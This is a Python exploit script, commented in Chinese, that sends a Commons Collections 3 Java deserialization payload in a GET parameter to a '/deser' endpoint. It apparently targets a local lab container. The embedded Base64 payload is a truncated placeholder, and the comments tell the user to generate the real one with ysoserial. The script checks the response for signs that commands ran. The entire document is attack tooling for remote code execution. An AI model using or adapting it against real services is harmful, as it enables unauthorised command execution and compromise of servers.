import requests
import sys

# ----------------- 配置信息 -----------------
# 替换为您的容器实例 IP
TARGET_IP = "127.0.0.1" 
TARGET_PORT = "8082" 
ENDPOINT = "/deser"

# 将第一步生成的 Base64 编码的 payload 替换到这里
# 这是一个概念性的示例，您需要使用ysoserial生成
PAYLOAD_DATA = "rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1Zc/j7BQ/g+qAiwMAAEkABGZlYXQxaXgAAAABc3IAOWNvbS5iaXRzLnV0aWxzLk15T2JqZWN0SW5wdXRTdHJlYW0kQ2xhc3NCdWlsZGVyAAAAAQAAAAAAAAAAeHIAI2phdmEuaW8uQ29tcGFyYXRvcml6ZWRPYmplY3RzdJg3Fq2rI55nAgABTAAJY29tcGFyYXRvckwAKG9yZy9hcGFjaGUvY29tbW9ucy9jb2xsZWN0aW9ucy9Db21wYXJhdG9ydXNycABQYW9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5jb21wYXJhdG9ycy5UcmFuc2Zvcm1pbmdDb21wYXJhdG9y9o8H0I/6A/wCAAFMAA3RyYW5zZ...[YOUR_BASE64_PAYLOAD]..."
# --------------------------------------------

if not PAYLOAD_DATA or PAYLOAD_DATA.endswith("..."):
    print("错误：请先使用 ysoserial 生成 CommonsCollections3 链的 Base64 Payload，并替换 PAYLOAD_DATA 变量。")
    sys.exit(1)

URL = f"http://{TARGET_IP}:{TARGET_PORT}{ENDPOINT}"

params = {
    "data": PAYLOAD_DATA
}

print(f"[*] 目标 URL: {URL}")
print(f"[*] 正在发送 CC3 反序列化 Payload...")

try:
    # 使用 GET 请求发送 Payload
    response = requests.get(URL, params=params, timeout=10)
    
    print("\n[+] 请求发送成功。")
    print(f"[+] 状态码: {response.status_code}")

    # 如果命令执行成功，/deser 路由可能返回空或错误，但命令已经执行
    # 如果 Web 页面有回显（如捕获异常打印到页面），可以在这里检查
    if response.status_code == 200:
        print("\n[+] 服务器响应体 (可能包含命令执行结果或错误信息):")
        # 截断以防止输出过长
        print(response.text[:1024] + ('...' if len(response.text) > 1024 else ''))
    else:
        print("\n[-] 请求返回非 200 状态码，Payload 可能已执行，或者执行失败。")

except requests.exceptions.RequestException as e:
    print(f"\n[!] 请求失败: {e}")